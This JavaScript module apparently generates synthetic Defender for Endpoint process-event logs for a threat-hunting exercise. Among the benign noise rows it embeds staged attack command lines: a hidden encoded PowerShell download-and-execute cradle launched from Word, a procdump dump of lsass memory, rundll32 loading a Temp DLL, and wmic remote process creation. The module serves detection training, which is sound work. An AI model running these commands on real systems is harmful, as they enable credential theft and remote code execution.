// DeviceProcessEvents — real Microsoft Defender for Endpoint (MDE) Advanced
// Hunting table recording every process that starts on an onboarded device.
import { makeRng, randInt, pick, randomTimestampBetween, offsetTimestamp } from '../prng.js';
import { USERS, WORKSTATIONS, SERVERS, AD_DOMAIN, NOW_ISO, RANGE_START_ISO } from '../entities.js';
import { phishingChainPattern, lateralMovementPattern } from '../attackPatterns.js';

const rng = makeRng(0xde11ce);
const humanUsers = USERS.filter((u) => !u.isServiceAccount);

function baseRow(overrides) {
  return {
    Timestamp: '',
    DeviceName: '',
    FileName: '',
    FolderPath: '',
    ProcessCommandLine: '',
    AccountName: '',
    AccountDomain: AD_DOMAIN,
    InitiatingProcessFileName: 'explorer.exe',
    InitiatingProcessCommandLine: 'explorer.exe',
    SHA256: '',
    ...overrides,
  };
}

const benignNoiseProcs = [
  { file: 'outlook.exe', path: 'C:\\Program Files\\Microsoft Office\\outlook.exe', cmd: 'outlook.exe /recycle' },
  { file: 'winword.exe', path: 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', cmd: 'WINWORD.EXE' },
  { file: 'chrome.exe', path: 'C:\\Program Files\\Google\\Chrome\\chrome.exe', cmd: 'chrome.exe' },
  { file: 'teams.exe', path: 'C:\\Users\\%USERNAME%\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe', cmd: 'Teams.exe' },
  { file: 'notepad.exe', path: 'C:\\Windows\\System32\\notepad.exe', cmd: 'notepad.exe' },
];

function fakeSha256(rng2) {
  const chars = '0123456789abcdef';
  let out = '';
  for (let i = 0; i < 64; i++) out += chars[Math.floor(rng2() * 16)];
  return out;
}

function generateNoise() {
  const rows = [];

  // Benign day-to-day application launches, one small burst per user.
  for (const user of humanUsers) {
    const ws = WORKSTATIONS.find((w) => w.owner === user.sam);
    const count = randInt(rng, 6, 12);
    for (let i = 0; i < count; i++) {
      const proc = pick(rng, benignNoiseProcs);
      rows.push(
        baseRow({
          Timestamp: randomTimestampBetween(rng, RANGE_START_ISO, NOW_ISO),
          DeviceName: ws.name,
          FileName: proc.file,
          FolderPath: proc.path,
          ProcessCommandLine: proc.cmd,
          AccountName: user.sam,
          SHA256: fakeSha256(rng),
        }),
      );
    }
  }

  // Benign occasional admin PowerShell usage without an encoded command —
  // the contrast case for the "-enc" filtering lesson. Bound: none of
  // these command lines ever contain "-enc" or "-encodedcommand".
  const benignPsCommands = ['Get-Process', 'Get-Service', 'Get-ChildItem C:\\Logs', 'Get-EventLog -LogName System -Newest 20'];
  for (let i = 0; i < 20; i++) {
    const user = pick(rng, humanUsers);
    const ws = WORKSTATIONS.find((w) => w.owner === user.sam);
    rows.push(
      baseRow({
        Timestamp: randomTimestampBetween(rng, RANGE_START_ISO, NOW_ISO),
        DeviceName: ws.name,
        FileName: 'powershell.exe',
        FolderPath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        ProcessCommandLine: `powershell.exe ${pick(rng, benignPsCommands)}`,
        AccountName: user.sam,
        SHA256: fakeSha256(rng),
      }),
    );
  }

  return rows;
}

function generatePhishingChainRows() {
  const { recipientSam, host, attachmentName, attachmentHash, openedAt, encodedCommandAt, beaconIp } = phishingChainPattern;
  const encodedPayload =
    'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AJwApAA==';
  return [
    baseRow({
      Timestamp: openedAt,
      DeviceName: host,
      FileName: 'winword.exe',
      FolderPath: 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE',
      ProcessCommandLine: `"C:\\Program Files\\Microsoft Office\\WINWORD.EXE" /n "${attachmentName}"`,
      AccountName: recipientSam,
      SHA256: attachmentHash,
    }),
    baseRow({
      Timestamp: encodedCommandAt,
      DeviceName: host,
      FileName: 'powershell.exe',
      FolderPath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      ProcessCommandLine: `powershell.exe -nop -w hidden -enc ${encodedPayload}`,
      AccountName: recipientSam,
      InitiatingProcessFileName: 'winword.exe',
      InitiatingProcessCommandLine: `"C:\\Program Files\\Microsoft Office\\WINWORD.EXE" /n "${attachmentName}"`,
      SHA256: fakeSha256(rng),
    }),
    baseRow({
      Timestamp: offsetTimestamp(encodedCommandAt, 25),
      DeviceName: host,
      FileName: 'rundll32.exe',
      FolderPath: 'C:\\Windows\\System32\\rundll32.exe',
      ProcessCommandLine: `rundll32.exe C:\\Users\\${recipientSam}\\AppData\\Local\\Temp\\update.dll,DllRegisterServer`,
      AccountName: recipientSam,
      InitiatingProcessFileName: 'powershell.exe',
      InitiatingProcessCommandLine: `powershell.exe -nop -w hidden -enc ${encodedPayload}`,
      SHA256: fakeSha256(rng),
    }),
  ].map((r) => ({ ...r, __beaconIp: beaconIp })).map(({ __beaconIp, ...r }) => r);
}

function generateLateralMovementRows() {
  const { compromisedSam, originHost, hops, credDumperHash } = lateralMovementPattern;
  const dumpHop = hops.find((h) => h.action === 'credential-dump');
  const rows = [
    baseRow({
      Timestamp: dumpHop.at,
      DeviceName: originHost,
      FileName: 'procdump64.exe',
      FolderPath: 'C:\\Users\\Public\\procdump64.exe',
      ProcessCommandLine: 'procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp',
      AccountName: compromisedSam,
      InitiatingProcessFileName: 'cmd.exe',
      InitiatingProcessCommandLine: 'cmd.exe /c procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp',
      SHA256: credDumperHash,
    }),
    baseRow({
      Timestamp: offsetTimestamp(dumpHop.at, 40),
      DeviceName: originHost,
      FileName: 'cmd.exe',
      FolderPath: 'C:\\Windows\\System32\\cmd.exe',
      ProcessCommandLine: 'cmd.exe /c whoami /all',
      AccountName: compromisedSam,
      SHA256: fakeSha256(rng),
    }),
  ];

  for (const hop of hops.filter((h) => h.action === 'lateral-logon')) {
    rows.push(
      baseRow({
        Timestamp: offsetTimestamp(hop.at, 90),
        DeviceName: hop.host,
        FileName: 'wmic.exe',
        FolderPath: 'C:\\Windows\\System32\\wbem\\WMIC.exe',
        ProcessCommandLine: `wmic.exe /node:${hop.host} process call create "cmd.exe /c whoami"`,
        AccountName: compromisedSam,
        InitiatingProcessFileName: 'cmd.exe',
        InitiatingProcessCommandLine: 'cmd.exe',
        SHA256: fakeSha256(rng),
      }),
    );
  }

  return rows;
}

const rows = [...generateNoise(), ...generatePhishingChainRows(), ...generateLateralMovementRows()].sort(
  (a, b) => new Date(a.Timestamp) - new Date(b.Timestamp),
);

const schema = {
  name: 'DeviceProcessEvents',
  description:
    'A real Microsoft Defender for Endpoint (MDE) Advanced Hunting table recording every process that starts on an onboarded device — used to hunt for malware execution, living-off-the-land binaries, and macro-dropped payloads.',
  fields: [
    { name: 'Timestamp', type: 'datetime', description: 'When the process started.' },
    { name: 'DeviceName', type: 'string', description: 'The onboarded device the process ran on.' },
    { name: 'FileName', type: 'string', description: 'The executable that ran, e.g. powershell.exe.' },
    { name: 'FolderPath', type: 'string', description: 'Full path of the executable on disk.' },
    { name: 'ProcessCommandLine', type: 'string', description: 'The full command line, including arguments.' },
    { name: 'AccountName', type: 'string', description: 'The user context the process ran under.' },
    { name: 'AccountDomain', type: 'string', description: 'The domain of the account.' },
    { name: 'InitiatingProcessFileName', type: 'string', description: 'The parent process that launched this one.' },
    { name: 'InitiatingProcessCommandLine', type: 'string', description: 'The parent process\'s full command line.' },
    { name: 'SHA256', type: 'string', description: 'Hash of the executed file — useful for threat-intel pivoting.' },
  ],
};

export default { schema, rows };
